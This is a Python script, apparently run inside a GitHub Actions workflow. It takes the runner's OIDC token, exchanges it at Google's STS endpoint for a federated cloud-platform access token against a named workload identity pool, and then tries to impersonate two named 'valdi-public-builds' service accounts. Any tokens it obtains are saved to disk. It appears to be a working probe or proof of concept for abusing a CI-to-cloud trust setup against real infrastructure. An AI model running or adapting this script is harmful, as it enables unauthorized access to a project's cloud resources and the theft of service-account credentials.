import json,os,base64,urllib.request,urllib.parse,sys
POOL="projects/728765869441/locations/global/workloadIdentityPools/github-actions/providers/github"
AUD="https://iam.googleapis.com/"+POOL
def get(url,hdr=None,data=None):
    req=urllib.request.Request(url,headers=hdr or {},data=data)
    try:
        with urllib.request.urlopen(req) as r: return r.status, r.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
u=os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"]+"&audience="+urllib.parse.quote(AUD,safe="")
s,b=get(u,{"Authorization":"bearer "+os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]})
jwt=json.loads(b)["value"]
p=jwt.split(".")[1]; p+="="*(-len(p)%4)
print("=== our own OIDC claims ==="); print(json.dumps(json.loads(base64.urlsafe_b64decode(p)),indent=1))
body=json.dumps({"audience":"//iam.googleapis.com/"+POOL,
 "grantType":"urn:ietf:params:oauth:grant-type:token-exchange",
 "requestedTokenType":"urn:ietf:params:oauth:token-type:access_token",
 "scope":"https://www.googleapis.com/auth/cloud-platform",
 "subjectTokenType":"urn:ietf:params:oauth:token-type:jwt","subjectToken":jwt}).encode()
s,b=get("https://sts.googleapis.com/v1/token",{"Content-Type":"application/json"},body)
print("=== STS exchange: HTTP",s,"===")
try: d=json.loads(b)
except Exception: print(b[:800]); sys.exit(0)
if "access_token" in d:
    print("RESULT: FEDERATED TOKEN ISSUED len=",len(d["access_token"]),"expires_in=",d.get("expires_in"))
    open(os.environ.get("RUNNER_TEMP","/tmp")+"/fed","w").write(d["access_token"])
    for sa in ["valdi-github-actions@valdi-public-builds.iam.gserviceaccount.com",
               "valdi-github-actions-ro@valdi-public-builds.iam.gserviceaccount.com"]:
        s2,b2=get("https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateAccessToken"%sa,
            {"Authorization":"Bearer "+d["access_token"],"Content-Type":"application/json"},
            json.dumps({"scope":["https://www.googleapis.com/auth/cloud-platform"]}).encode())
        try: d2=json.loads(b2)
        except Exception: d2={}
        if "accessToken" in d2:
            print("IMPERSONATION OK:",sa,"tokenlen=",len(d2["accessToken"]))
            open(os.environ.get("RUNNER_TEMP","/tmp")+"/sa_"+sa.split("@")[0],"w").write(d2["accessToken"])
        else:
            print("IMPERSONATION DENIED:",sa,"HTTP",s2,json.dumps(d2)[:500])
else:
    print("BODY:",json.dumps(d,indent=1)[:1500])
